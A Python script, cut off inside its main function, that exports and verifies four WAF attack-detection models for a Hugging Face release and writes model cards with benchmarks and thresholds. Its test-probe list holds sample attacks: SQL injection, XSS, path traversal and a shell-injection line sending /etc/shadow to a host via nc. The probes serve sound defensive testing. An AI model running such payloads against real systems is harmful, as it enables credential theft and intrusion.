"""Package and verify the four WaFi WAF attack champion models for Hugging Face Hub release.

Exports clean, renamed model bundles into `checkpoints/hf-release/` (gitignored):
  - waf-attack-transformer/         (former k2_splicehard — overall winner)
  - waf-attack-cnn/                 (former u1_k2data)
  - waf-attack-student/             (former t2_pad3 — fastest CPU)
  - waf-attack-deberta-v3-xsmall/   (former deberta_pad — offline teacher, HF-native format)

Usage:
    uv run --no-sync python experiments/eval/export_hf_release.py
    uv run --no-sync python experiments/eval/export_hf_release.py --publish --repo-id huangyingting/wafi-models --public
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import shutil
import sys
from pathlib import Path
from typing import Any

import numpy as np
import torch
from safetensors import safe_open
from safetensors.torch import load_file, save_file

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "data"))
import paths  # noqa: F401
from cnn_model import CnnRecipe
from deberta_teacher_model import Deberta, TeacherRecipe
from paths import OUT as SHARED_DATA, REPO_ROOT, WORK
from student_model import BUDGETS, Recipe, Referee
from transformer_model import TransformerRecipe

CLASSES = [
    "sql",
    "lookup",
    "path",
    "xss",
    "shell",
    "template",
    "nosql",
    "ssrf",
    "xml",
    "deser",
    "ldap",
    "xpath",
    "code",
]

TEST_PROBES = [
    b"hello world",
    b"page=2&sort=asc",
    b"' UNION SELECT username,password FROM users-- ",
    b"<script>alert(document.cookie)</script>",
    b"../../../../etc/passwd",
    b"; cat /etc/shadow | nc 10.0.0.1 4444",
]


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def count_params(tensors: dict[str, torch.Tensor]) -> int:
    return sum(t.numel() for t in tensors.values())


def load_safetensors_meta(path: Path) -> dict[str, str]:
    with safe_open(str(path), framework="pt") as f:
        return dict(f.metadata() or {})


def compute_seed_calibration(
    ref_sel: Referee,
    ref_cnf: Referee,
    npz_path: Path,
) -> dict[str, Any]:
    npz = dict(np.load(npz_path))
    rep_sel = ref_sel.report(npz)
    rep_cnf = ref_cnf.report(npz)
    thresholds: dict[str, dict[str, float]] = {"uncapped": {}, "cap10": {}}
    confirm_fpr_at_selection_threshold: dict[str, float] = {}
    for b in BUDGETS:
        key = f"fpr_{b * 100:.1f}pct"
        cut_uncap = float(ref_sel.cutoff(npz["val"][ref_sel.benign], b, cap=None))
        cut_cap10 = float(ref_sel.cutoff(npz["val"][ref_sel.benign], b, cap=10))
        thresholds["uncapped"][key] = round(cut_uncap, 6)
        thresholds["cap10"][key] = round(cut_cap10, 6)
        confirm_fpr_at_selection_threshold[key] = round(
            100.0 * float((npz["val"][ref_cnf.benign] > cut_uncap).mean()), 3
        )
    return {
        "thresholds": thresholds,
        "selection_half": {
            "composite_uncapped": rep_sel["score"],
            "composite_cap10": rep_sel["caps"]["10"],
            "fpr_0.1pct": {
                "select_macro": rep_sel["0.001"]["select_macro"],
                "holdout_macro": rep_sel["0.001"]["holdout_macro"],
                "hold_long_miss": rep_sel["0.001"]["hold_long_miss"],
                "long_benign_alarm": rep_sel["0.001"]["long_benign_alarm"],
            },
            "fpr_0.5pct": {
                "select_macro": rep_sel["0.005"]["select_macro"],
                "holdout_macro": rep_sel["0.005"]["holdout_macro"],
                "hold_long_miss": rep_sel["0.005"]["hold_long_miss"],
                "long_benign_alarm": rep_sel["0.005"]["long_benign_alarm"],
            },
        },
        "confirmation_half": {
            "composite_uncapped": rep_cnf["score"],
            "composite_cap10": rep_cnf["caps"]["10"],
            "fpr_0.1pct": {
                "confirm_macro": rep_cnf["0.001"]["select_macro"],
                "confirm_long_miss": rep_cnf["0.001"]["long_miss"],
                "long_benign_alarm": rep_cnf["0.001"]["long_benign_alarm"],
            },
            "fpr_0.5pct": {
                "confirm_macro": rep_cnf["0.005"]["select_macro"],
                "confirm_long_miss": rep_cnf["0.005"]["long_miss"],
                "long_benign_alarm": rep_cnf["0.005"]["long_benign_alarm"],
            },
            "actual_fpr_using_selection_threshold_pct": confirm_fpr_at_selection_threshold,
        },
    }


def score_small_model_probes(recipe_obj: Any, weights_path: Path) -> np.ndarray:
    data = np.frombuffer(b"".join(TEST_PROBES), dtype=np.uint8)
    lengths = np.array([len(p) for p in TEST_PROBES], dtype=np.int64)
    views = np.zeros(len(TEST_PROBES), dtype=np.int64)
    table = recipe_obj.table(data, lengths, views)
    model = recipe_obj.model().to(table.start.device)
    model.load_state_dict(load_file(str(weights_path), device=str(table.start.device)), strict=True)
    model.eval()
    with torch.inference_mode():
        logits = table.forward(model, np.arange(len(TEST_PROBES)), drop=0.0)
    return logits.detach().cpu().numpy()


def export_small_family(
    *,
    release_dir: Path,
    folder_name: str,
    former_name: str,
    family: str,
    src_run_dir: Path,
    champion_json: Path,
    recipe_cls: Any,
    final_report: dict[str, Any],
    final_key: str,
    cpu_key: str,
    data_meta: dict[str, Any],
    ref_sel: Referee,
    ref_cnf: Referee,
    summary_blurb: str,
    readme_body: str,
) -> dict[str, Any]:
    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)

    champ = json.loads(champion_json.read_text("utf-8"))
    recipe_dict = champ["recipe"]
    # Build recipe object with init="" so it doesn't try to load local pretrained .pt during inference construction
    infer_recipe_dict = dict(recipe_dict)
    if "init" in infer_recipe_dict:
        infer_recipe_dict["init"] = ""
    recipe_obj = recipe_cls(**infer_recipe_dict)

    seed_files = [
        (1, "model.safetensors"),
        (2, "model_seed2.safetensors"),
        (3, "model_seed3.safetensors"),
    ]
    per_seed: dict[str, Any] = {}
    param_count = 0
    file_sizes_mib: dict[str, float] = {}

    for seed, dst_name in seed_files:
        src_st = src_run_dir / f"seed{seed}.safetensors"
        src_npz = src_run_dir / f"seed{seed}.npz"
        dst_st = out_dir / dst_name
        src_meta = load_safetensors_meta(src_st)
        tensors = {k: v.contiguous() for k, v in load_file(str(src_st), device="cpu").items()}
        param_count = count_params(tensors)
        meta = {
            "format": "pt",
            "model_name": folder_name,
            "former_experiment_id": former_name,
            "family": family,
            "seed": str(seed),
            "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
            "data_id": src_meta.get("data_id", ""),
            "recipe": json.dumps(recipe_dict, sort_keys=True),
        }
        save_file(tensors, str(dst_st), metadata=meta)
        file_sizes_mib[dst_name] = round(dst_st.stat().st_size / (1 << 20), 2)

        # Verify bit-exact tensor equality and live forward-pass parity
        orig_tensors = load_file(str(src_st), device="cpu")
        reloaded_tensors = load_file(str(dst_st), device="cpu")
        assert set(orig_tensors) == set(reloaded_tensors), f"{folder_name} seed{seed} tensor keys differ"
        for k in orig_tensors:
            assert torch.equal(orig_tensors[k], reloaded_tensors[k]), (
                f"{folder_name} seed{seed} tensor {k} is not bit-exact"
            )
        orig_logits = score_small_model_probes(recipe_obj, src_st)
        new_logits = score_small_model_probes(recipe_obj, dst_st)
        max_diff = float(np.max(np.abs(orig_logits - new_logits)))
        assert max_diff < 1e-5, f"{folder_name} seed{seed} parity mismatch: {max_diff}"
        # Sanity check: SQLi/XSS/Path/Shell probes score higher than ordinary benign probes
        benign_max = float(new_logits[:2, 0].max())
        attack_min = float(new_logits[2:, 0].min())
        assert attack_min > benign_max, (
            f"{folder_name} seed{seed} probe sanity failed: benign_max={benign_max:.3f}, attack_min={attack_min:.3f}"
        )

        cal = compute_seed_calibration(ref_sel, ref_cnf, src_npz)
        cal["file"] = dst_name
        cal["size_mib"] = file_sizes_mib[dst_name]
        cal["probe_parity_max_abs_diff"] = max_diff
        per_seed[f"seed{seed}"] = cal

    sel_3seed = final_report["selection_half"][final_key]
    cnf_3seed = final_report["confirmation_half"][final_key]
    pad_3seed = final_report["hidden_in_padding"][final_key]
    cpu_ms = final_report["cpu_ms"][cpu_key]

    config = {
        "model_name": folder_name,
        "former_experiment_id": former_name,
        "family": family,
        "version": "v1",
        "summary": summary_blurb,
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
        "data_sha256": data_meta["sha256"],
        "dtype": "float32",
        "parameters": param_count,
        "primary_checkpoint": "model.safetensors",
        "primary_seed": 1,
        "additional_checkpoints": {
            "seed2": "model_seed2.safetensors",
            "seed3": "model_seed3.safetensors",
        },
        "weights_mib": file_sizes_mib,
        "output_schema": {
            "shape": [14],
            "index_0": "attack_logit",
            "indices_1_to_13": CLASSES,
            "decision_rule": "Flag request as attack when max_field_logit > threshold",
        },
        "recipe": recipe_dict,
        "thresholds": per_seed["seed1"]["thresholds"],
        "three_seed_summary": {
            "selection_half_capped10": sel_3seed["caps"]["10"],
            "selection_half_uncapped": sel_3seed["score"],
            "confirmation_half_capped10": cnf_3seed["caps"]["10"],
            "confirmation_half_uncapped": cnf_3seed["score"],
            "confirmation_macro_0.1pct": cnf_3seed["0.001"]["select_macro"],
            "confirmation_macro_0.5pct": cnf_3seed["0.005"]["select_macro"],
            "holdout_macro_0.1pct": sel_3seed["0.001"]["holdout_macro"],
            "holdout_macro_0.5pct": sel_3seed["0.005"]["holdout_macro"],
            "holdout_long_miss_0.5pct": sel_3seed["0.005"]["hold_long_miss"],
            "padding_worst_recall_0.5pct": round(pad_3seed["0.005"]["worst"], 2),
            "long_benign_fpr_selection_0.5pct": sel_3seed["0.005"]["long_benign_alarm"],
            "long_benign_fpr_confirmation_0.5pct": cnf_3seed["0.005"]["long_benign_alarm"],
            "cpu_single_thread_ms": {
                "p50": cpu_ms[0],
                "p95": cpu_ms[1],
                "p99": cpu_ms[2],
            },
        },
        "seeds": per_seed,
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    (out_dir / "config.json").write_text(json.dumps(config, indent=2) + "\n", encoding="utf-8")
    (out_dir / "README.md").write_text(readme_body.strip() + "\n", encoding="utf-8")
    return config


def export_deberta_xsmall(
    *,
    release_dir: Path,
    final_report: dict[str, Any],
    data_meta: dict[str, Any],
    ref_sel: Referee,
    ref_cnf: Referee,
) -> dict[str, Any]:
    from transformers import AutoConfig, AutoModelForSequenceClassification, AutoTokenizer

    folder_name = "waf-attack-deberta-v3-xsmall"
    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)

    src_st = WORK / "distill/teachers/deberta_pad/seed1.safetensors"
    src_meta = load_safetensors_meta(src_st)
    src_tensors = load_file(str(src_st), device="cpu")

    hf_tensors: dict[str, torch.Tensor] = {}
    lang_tensors: dict[str, torch.Tensor] = {}
    for k, v in src_tensors.items():
        if k.startswith("base."):
            hf_tensors[k[len("base.") :]] = v.contiguous()
        else:
            lang_tensors[k] = v.contiguous()

    assert len(hf_tensors) == 202, f"Expected 202 HF tensors, got {len(hf_tensors)}"
    assert sorted(lang_tensors.keys()) == ["lang.bias", "lang.weight"], f"Unexpected aux keys: {lang_tensors.keys()}"

    # Build clean HF config & tokenizer from local microsoft/deberta-v3-xsmall cache
    hf_cfg = AutoConfig.from_pretrained(
        "microsoft/deberta-v3-xsmall",
        local_files_only=True,
        num_labels=2,
        id2label={0: "BENIGN", 1: "ATTACK"},
        label2id={"BENIGN": 0, "ATTACK": 1},
    )
    hf_cfg.dtype = "float32"
    hf_cfg.architectures = ["DebertaV2ForSequenceClassification"]
    hf_cfg.save_pretrained(str(out_dir))

    tokenizer = AutoTokenizer.from_pretrained("microsoft/deberta-v3-xsmall", local_files_only=True)
    tokenizer.save_pretrained(str(out_dir))

    # Save standard HF model.safetensors + auxiliary 13-class head lang_head.safetensors
    model_st = out_dir / "model.safetensors"
    lang_st = out_dir / "lang_head.safetensors"
    save_file(
        hf_tensors,
        str(model_st),
        metadata={
            "format": "pt",
            "model_name": folder_name,
            "former_experiment_id": "deberta_pad",
            "base_model": "microsoft/deberta-v3-xsmall",
            "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
            "data_id": src_meta.get("data_id", ""),
        },
    )
    save_file(
        lang_tensors,
        str(lang_st),
        metadata={
            "format": "pt",
            "classes": json.dumps(CLASSES),
            "input": "deberta pooler output (384-d)",
        },
    )

    # Verify numerical parity between original Deberta wrapper and HF AutoModelForSequenceClassification
    device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
    orig_model = Deberta("microsoft/deberta-v3-xsmall").to(device)
    orig_model.load_state_dict(load_file(str(src_st), device=str(device)), strict=True)
    orig_model.eval()

    hf_model = AutoModelForSequenceClassification.from_pretrained(str(out_dir), local_files_only=True).to(device)
    hf_model.eval()
    hf_tok = AutoTokenizer.from_pretrained(str(out_dir), local_files_only=True)

    probe_texts = [p.decode("utf-8", "replace") for p in TEST_PROBES]
    enc = hf_tok(probe_texts, padding=True, truncation=True, max_length=512, return_tensors="pt").to(device)
    with torch.inference_mode():
        orig_out = orig_model(enc["input_ids"])
        hf_out = hf_model(input_ids=enc["input_ids"], attention_mask=enc["attention_mask"]).logits
        hf_attack = hf_out[:, 1] - hf_out[:, 0]
        # Verify aux head too via pooler output
        pooled = hf_model.pooler(
            hf_model.deberta(enc["input_ids"], attention_mask=enc["attention_mask"]).last_hidden_state
        )
        lw = lang_tensors["lang.weight"].to(device)
        lb = lang_tensors["lang.bias"].to(device)
        hf_lang = torch.nn.functional.linear(pooled, lw, lb)

    attack_diff = float((orig_out[:, 0] - hf_attack).abs().max().item())
    lang_diff = float((orig_out[:, 1:] - hf_lang).abs().max().item())
    assert attack_diff < 1e-5, f"DeBERTa attack logit parity mismatch: {attack_diff}"
    assert lang_diff < 1e-5, f"DeBERTa lang head parity mismatch: {lang_diff}"
    assert float(hf_attack[2:].min().item()) > float(hf_attack[:2].max().item()), "DeBERTa probe sanity failed"

    # Calibrate thresholds from deberta_partial.npz on selection half
    deb_npz = dict(np.load(WORK / "distill/deberta_partial.npz"))
    val_scores = deb_npz["seed1"]
    thresholds: dict[str, dict[str, float]] = {"uncapped": {}, "cap10": {}}
    sel_macros: dict[str, float] = {}
    cnf_macros: dict[str, float] = {}
    cnf_fprs: dict[str, float] = {}
    for b in BUDGETS:
        key = f"fpr_{b * 100:.1f}pct"
        cut_uncap = float(ref_sel.cutoff(val_scores[ref_sel.benign], b, cap=None))
        cut_cap10 = float(ref_sel.cutoff(val_scores[ref_sel.benign], b, cap=10))
        thresholds["uncapped"][key] = round(cut_uncap, 6)
        thresholds["cap10"][key] = round(cut_cap10, 6)
        sel_macros[key] = round(float(100.0 * (ref_sel.weight[0].T @ (val_scores[ref_sel.attack] > cut_uncap)).mean()), 3)
        cnf_macros[key] = round(float(100.0 * (ref_cnf.weight[0].T @ (val_scores[ref_cnf.attack] > cut_uncap)).mean()), 3)
        cnf_fprs[key] = round(100.0 * float((val_scores[ref_cnf.benign] > cut_uncap).mean()), 3)

    recipe_dict = json.loads(src_meta.get("recipe", "{}")) or TeacherRecipe().dump()
    teacher_rep = final_report["teacher"]
    t_row = teacher_rep["deberta-v3-xsmall"]

    wafi_cfg = {
        "model_name": folder_name,
        "former_experiment_id": "deberta_pad",
        "family": "deberta_teacher",
        "role": "offline_teacher",
        "version": "v1",
        "base_model": "microsoft/deberta-v3-xsmall",
        "base_model_license": "MIT",
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
        "data_sha256": data_meta["sha256"],
        "dtype": "float32",
        "parameters": count_params(hf_tensors) + count_params(lang_tensors),
        "hf_parameters": count_params(hf_tensors),
        "aux_lang_head_file": "lang_head.safetensors",
        "weights_mib": {
            "model.safetensors": round(model_st.stat().st_size / (1 << 20), 2),
            "lang_head.safetensors": round(lang_st.stat().st_size / (1 << 20), 4),
        },
        "windowing": {
            "window_tokens": 510,
            "overlap_tokens": 64,
            "max_sequence_length": 512,
            "aggregation": "max over windows, max over request fields",
        },
        "output_schema": {
            "hf_logits_shape": [2],
            "hf_id2label": {"0": "BENIGN", "1": "ATTACK"},
            "attack_score_formula": "logits[:, 1] - logits[:, 0]",
            "aux_lang_head_classes": CLASSES,
            "decision_rule": "Flag request as attack when max_field_score > threshold",
        },
        "recipe": recipe_dict,
        "thresholds": thresholds,
        "metrics_seed1": {
            "selection_half_uncapped_macro_pct": sel_macros,
            "confirmation_half_uncapped_macro_pct": cnf_macros,
            "confirmation_half_actual_fpr_at_selection_threshold_pct": cnf_fprs,
            "partial_teacher_comparison_cap10": {
                "note": teacher_rep["note"],
                "select_0.1pct": t_row[0],
                "group1_unseen_0.1pct": t_row[1],
                "select_0.5pct": t_row[2],
                "group1_unseen_0.5pct": t_row[3],
                "mean": t_row[4],
                "long_benign_alarm_0.5pct": t_row[5],
            },
            "ensemble_with_transformer_k2_cap10_mean": teacher_rep["k2+xsmall"][4],
        },
        "parity_check": {
            "attack_logit_max_abs_diff": attack_diff,
            "lang_head_max_abs_diff": lang_diff,
        },
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    (out_dir / "wafi_config.json").write_text(json.dumps(wafi_cfg, indent=2) + "\n", encoding="utf-8")

    readme = f"""# `waf-attack-deberta-v3-xsmall`

Offline WAF attack detection **teacher** fine-tuned from [`microsoft/deberta-v3-xsmall`](https://huggingface.co/microsoft/deberta-v3-xsmall) (MIT) on [`huangyingting/wafi-datasets`](https://huggingface.co/datasets/huangyingting/wafi-datasets) (`20261231_v3.4`).

> **Internal experiment ID:** `deberta_pad` (Path 4 Teacher, seed 1, full training split).  
> **Intended use:** Offline labeling, hard-example auditing, and offline ensembling with `waf-attack-transformer` (not for inline gateway serving due to transformer inference cost).

## Highlights

- **Parameters:** 70.84M (`model.safetensors`: 270.22 MiB FP32; optional 13-class auxiliary head in `lang_head.safetensors`: 20 KiB).
- **Direct Hugging Face `transformers` compatibility:** Loads out of the box with `AutoModelForSequenceClassification` and `AutoTokenizer`.
- **Selection-half macro recall (uncapped, 1 seed):** **96.99%** at 0.1% FPR · **99.21%** at 0.5% FPR.
- **Untouched confirmation-half macro recall (at selection threshold):** **94.42%** (0.02% actual FPR) · **99.20%** (0.97% actual FPR).
- **Partial cap-10 teacher benchmark (selection + unseen group 1):** **93.53** standalone vs. 92.37 for `waf-attack-transformer`; **95.63** when ensembled with `waf-attack-transformer` (95% CI of ensemble gain over standalone xsmall: `[+1.01, +3.27]`).

## Files

| File | Description |
| --- | --- |
| `model.safetensors` | Standard HF `DebertaV2ForSequenceClassification` weights (202 tensors, FP32) |
| `config.json` | Standard HF model config (`0: BENIGN`, `1: ATTACK`) |
| `tokenizer.json`, `tokenizer_config.json` | DeBERTa-v3 fast SentencePiece tokenizer |
| `lang_head.safetensors` | Optional 13-class auxiliary attack-language linear head (`384 -> 13`) on top of the pooler output |
| `wafi_config.json` | WaFi training recipe, windowing spec (`510` tokens / `64` overlap), calibrated thresholds, and metrics |

## Quickstart

```python
import torch
from transformers import AutoModelForSequenceClassification, AutoTokenizer

repo = "huangyingting/wafi-models"
sub = "waf-attack-deberta-v3-xsmall"

tokenizer = AutoTokenizer.from_pretrained(repo, subfolder=sub)
model = AutoModelForSequenceClassification.from_pretrained(repo, subfolder=sub).eval()

values = [
    "page=2&sort=asc",
    "' UNION SELECT username,password FROM users-- ",
]
batch = tokenizer(values, padding=True, truncation=True, max_length=512, return_tensors="pt")
with torch.inference_mode():
    logits = model(**batch).logits
    attack_scores = (logits[:, 1] - logits[:, 0]).tolist()

# Selection-half calibrated thresholds (uncapped request FPR):
#   0.1% FPR: {thresholds['uncapped']['fpr_0.1pct']}
#   0.5% FPR: {thresholds['uncapped']['fpr_0.5pct']}
print(attack_scores)
```

For fields exceeding 510 tokens, split into overlapping 510-token windows (stride 446, overlap 64) and take the maximum `logits[:, 1] - logits[:, 0]` across windows and across fields of an HTTP request.

## Caveats

- The DeBERTa-v3 SentencePiece tokenizer collapses newlines and runs of spaces into a single space, which weakens sensitivity to line-break attacks (e.g., CRLF injection). Pair with byte-level `waf-attack-transformer` for best coverage.
- Only full-data seed 1 was trained for the teacher release.
- See [`docs/07-distillation-and-teacher.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/07-distillation-and-teacher.md) for the full retrospective and comparison against `deberta-v3-base`.
"""
    (out_dir / "README.md").write_text(readme.strip() + "\n", encoding="utf-8")
    return wafi_cfg


def build_root_readme(
    t_cfg: dict[str, Any],
    c_cfg: dict[str, Any],
    s_cfg: dict[str, Any],
    d_cfg: dict[str, Any],
) -> str:
    return f"""---
license: other
license_name: see-model-card
license_link: https://huggingface.co/huangyingting/wafi-models#license-and-provenance
datasets:
  - huangyingting/wafi-datasets
library_name: safetensors
pipeline_tag: text-classification
tags:
  - cybersecurity
  - waf
  - web-security
  - intrusion-detection
  - sql-injection
  - xss
  - deberta-v3
  - pytorch
---

# WaFi WAF Attack Detection Models

Trained SafeTensors checkpoints for [WaFi](https://github.com/huangyingting/wafi-models), evaluating HTTP request field values across **13 attack classes** (`sql`, `lookup`, `path`, `xss`, `shell`, `template`, `nosql`, `ssrf`, `xml`, `deser`, `ldap`, `xpath`, `code`) plus a primary binary attack score.

All four models were trained on the same dataset snapshot ([`huangyingting/wafi-datasets`](https://huggingface.co/datasets/huangyingting/wafi-datasets), `20261231_v3.4`) and compared under the same request-level false-positive budgets (`0.1%` and `0.5%` FPR) on an untouched confirmation split and 18 held-out unseen attack sources. Full training code, ablations, and bilingual retrospectives live in [`github.com/huangyingting/wafi-models`](https://github.com/huangyingting/wafi-models).

## Published Models

| Folder | Former ID | Architecture | Params | Primary file (FP32) | Extra seeds | Best for |
| --- | --- | --- | ---: | ---: | --- | --- |
| [`waf-attack-transformer/`](waf-attack-transformer/) | `k2_splicehard` | Byte 2–5-gram + Conv1D + 4-head RoPE Attention (2 layers) | 2.27M | `model.safetensors` (8.67 MiB) | `seed2`, `seed3` | **Overall winner** — highest standalone recall & padding resilience |
| [`waf-attack-cnn/`](waf-attack-cnn/) | `u1_k2data` | Byte 2–5-gram + 3-layer Dilated 1D CNN | 2.34M | `model.safetensors` (8.92 MiB) | `seed2`, `seed3` | Strong pure-convolution runner-up |
| [`waf-attack-student/`](waf-attack-student/) | `t2_pad3` | Hashed byte 2–5-gram EmbeddingBag + SiLU MLP | 4.21M | `model.safetensors` (16.06 MiB) | `seed2`, `seed3` | **Fastest CPU** (~3× lower latency than Transformer/CNN) |
| [`waf-attack-deberta-v3-xsmall/`](waf-attack-deberta-v3-xsmall/) | `deberta_pad` | Fine-tuned `microsoft/deberta-v3-xsmall` (12L, 6H, 384d) | 70.84M | `model.safetensors` (270.22 MiB) | 1 seed | **Offline teacher** — HF `transformers`-native, strongest ensemble partner |

Every folder contains lossless FP32 SafeTensors weights verified bit-for-bit against the original evaluation checkpoints, calibrated selection-half thresholds (`0.1%` and `0.5%` FPR), full `config.json` metadata, and a model card. Checksums for every file live in [`SHA256SUMS.txt`](SHA256SUMS.txt).

## Benchmark Summary

### Three online-candidate families (3-seed averages, `20261231_v3.4`)

| Metric | `waf-attack-student` | `waf-attack-cnn` | **`waf-attack-transformer`** |
| --- | ---: | ---: | ---: |
| Selection half, capped score (cap 10) | 92.00 | 93.81 | **94.23** |
| **Untouched confirmation half, capped score (cap 10)** | 87.31 | 86.79 | **91.84** |
| Confirmation half, 13-class macro recall (`0.1%` / `0.5%` FPR) | 90.3% / 96.3% | 88.9% / 98.0% | **95.9% / 98.5%** |
| 18 unseen attack sources, 13-class macro recall (`0.1%` / `0.5%` FPR) | 82.7% / 88.0% | 86.1% / 88.8% | **87.5% / 91.5%** |
| Unseen sources, long-attack (>512 B) miss rate (`0.5%` FPR) | 49.9% | 36.0% | **30.8%** |
| Short attacks hidden inside 1–8 KiB padding, worst of 6 types (`0.5%` FPR) | 76.5% | 91.4% | **95.0%** |
| Long-field benign request FPR, selection / confirmation (`0.5%` FPR) | **0.041% / 0.067%** | 0.082% / 0.101% | 0.082% / 0.107% |
| Selection threshold applied to confirmation half, actual FPR (`0.1%` / `0.5%`) | 0.46% / 0.63% | 0.23% / 0.70% | **0.21% / 0.45%** |
| Single-thread PyTorch CPU latency, P50 / P95 / P99 (ms/request) | **0.86 / 3.45 / 6.63** | 2.77 / 12.12 / 23.43 | 2.87 / 11.89 / 25.82 |

### Offline teacher (`waf-attack-deberta-v3-xsmall`, 1 seed)

Evaluated on the selection half + unseen-source group 1 (cap 10, `reports/waf_attack_final_v1.json`):

| Model | Select `0.1%` | Group 1 `0.1%` | Select `0.5%` | Group 1 `0.5%` | Mean | Long-field FPR (`0.5%`) |
| --- | ---: | ---: | ---: | ---: | ---: | ---: |
| `waf-attack-transformer` (3-seed mean) | 96.8% | 84.8% | 98.5% | 89.5% | 92.37 | 0.25% |
| **`waf-attack-deberta-v3-xsmall`** (1 seed) | **98.1%** | 83.9% | **99.3%** | **92.8%** | **93.53** | 0.46% |
| **`waf-attack-transformer` + `deberta-v3-xsmall` ensemble** | **99.1%** | **89.0%** | **99.6%** | **94.9%** | **95.63** | **0.14%** |

## Quickstart

### 1. Offline Teacher with Hugging Face `transformers`

```python
import torch
from transformers import AutoModelForSequenceClassification, AutoTokenizer

repo = "huangyingting/wafi-models"
sub = "waf-attack-deberta-v3-xsmall"

tok = AutoTokenizer.from_pretrained(repo, subfolder=sub)
model = AutoModelForSequenceClassification.from_pretrained(repo, subfolder=sub).eval()

batch = tok(["page=2&sort=asc", "' UNION SELECT 1,2-- "], padding=True, truncation=True, max_length=512, return_tensors="pt")
with torch.inference_mode():
    logits = model(**batch).logits
    attack_scores = (logits[:, 1] - logits[:, 0]).tolist()
```

### 2. Byte-level Transformer, CNN, and Student (PyTorch + SafeTensors)

The three small models use custom byte n-gram architectures defined in [`github.com/huangyingting/wafi-models`](https://github.com/huangyingting/wafi-models) (`experiments/transformer/transformer_model.py`, `experiments/cnn/cnn_model.py`, `experiments/student/student_model.py`):

```python
import json
import numpy as np
import torch
from huggingface_hub import hf_hub_download
from safetensors.torch import load_file

# Clone https://github.com/huangyingting/wafi-models and add experiments/data to sys.path
from transformer_model import TransformerRecipe

cfg_path = hf_hub_download("huangyingting/wafi-models", "waf-attack-transformer/config.json")
weights_path = hf_hub_download("huangyingting/wafi-models", "waf-attack-transformer/model.safetensors")

cfg = json.loads(open(cfg_path).read())
recipe_kwargs = dict(cfg["recipe"], init="")
recipe = TransformerRecipe(**recipe_kwargs)
model = recipe.model().eval()
model.load_state_dict(load_file(weights_path), strict=True)

samples = [b"page=2&sort=asc", b"' UNION SELECT username,password FROM users-- "]
data = np.frombuffer(b"".join(samples), dtype=np.uint8)
lengths = np.array([len(s) for s in samples], dtype=np.int64)
views = np.zeros(len(samples), dtype=np.int64)
table = recipe.table(data, lengths, views)

with torch.inference_mode():
    logits = table.forward(model.to(table.start.device), np.arange(len(samples)), drop=0.0)
attack_logits = logits[:, 0].cpu().tolist()
```

## Thresholds & Deployment Guidance

- **Do not deploy straight into blocking mode.** False-positive rates drift when traffic shifts to new sites (e.g., `0.1%` budget became `0.21%` on the untouched confirmation half and `1.5%`–`2.4%` on BlazeHTTP). Start in **detect / log-only** mode and recalibrate thresholds on your own benign traffic.
- **Request-level aggregation:** Each model scores individual HTTP field values (query params, form/JSON leaves, path segments, headers, cookies) using overlapping windows (`512` bytes / `256` overlap for the small models; `510` tokens / `64` overlap for DeBERTa). A request's score is the maximum score across its windows and fields.
- **Primary seed thresholds (calibrated on the selection half, uncapped request FPR):**
  - `waf-attack-transformer` (`seed1`): `0.1%` FPR = `{t_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` FPR = `{t_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `waf-attack-cnn` (`seed1`): `0.1%` FPR = `{c_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` FPR = `{c_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `waf-attack-student` (`seed1`): `0.1%` FPR = `{s_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` FPR = `{s_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `waf-attack-deberta-v3-xsmall` (`seed1`): `0.1%` FPR = `{d_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` FPR = `{d_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
- **Known gaps:** ~30.8% of unseen long attacks (>512 B) are still missed by `waf-attack-transformer`, and business-logic / syntax-free abuse is out of scope.

## License and Provenance

- **Training code & docs:** [`huangyingting/wafi-models`](https://github.com/huangyingting/wafi-models)
- **Training & evaluation dataset:** [`huangyingting/wafi-datasets`](https://huggingface.co/datasets/huangyingting/wafi-datasets) (`20261231_v3.4`); upstream data licenses are documented in [`wafi-datasets/LICENSES.md`](https://github.com/huangyingting/wafi-datasets/blob/main/LICENSES.md).
- **`waf-attack-deberta-v3-xsmall` base model:** Fine-tuned from [`microsoft/deberta-v3-xsmall`](https://huggingface.co/microsoft/deberta-v3-xsmall) (MIT License).
"""


def write_sha256sums(release_dir: Path) -> None:
    lines: list[str] = []
    for p in sorted(release_dir.rglob("*")):
        if p.is_file() and p.name != "SHA256SUMS.txt":
            rel = p.relative_to(release_dir).as_posix()
            lines.append(f"{sha256_file(p)}  {rel}")
    (release_dir / "SHA256SUMS.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")


def main() -> int:
    parser = argparse.ArgumentParser(description="Build and optionally publish WaFi Hugging Face model release.")
    parser.add_argument(
        "--out-dir",
        type=Path,
        default=REPO_ROOT / "checkpoints/hf-release",
        help="Target staging directory (default: checkpoints/hf-release)",
    )
    parser.add_argument("--publish", action="store_true", help="Upload staged release to Hugging Face Hub")
    parser.add_argument("--repo-id", default="huangyingting/wafi-models", help="Hugging Face model repo ID")
    parser.add_argument("--public", action="store_true", help="Make the Hugging Face repo public")
    parser.add_argument(
        "--message",
        default="release: publish renamed WaFi WAF attack champion models (transformer, cnn, student, deberta-v3-xsmall)",
    )
    args = parser.parse_args()

    out_dir = args.out_dir.resolve()
    if out_dir.exists():
        shutil.rmtree(out_dir)
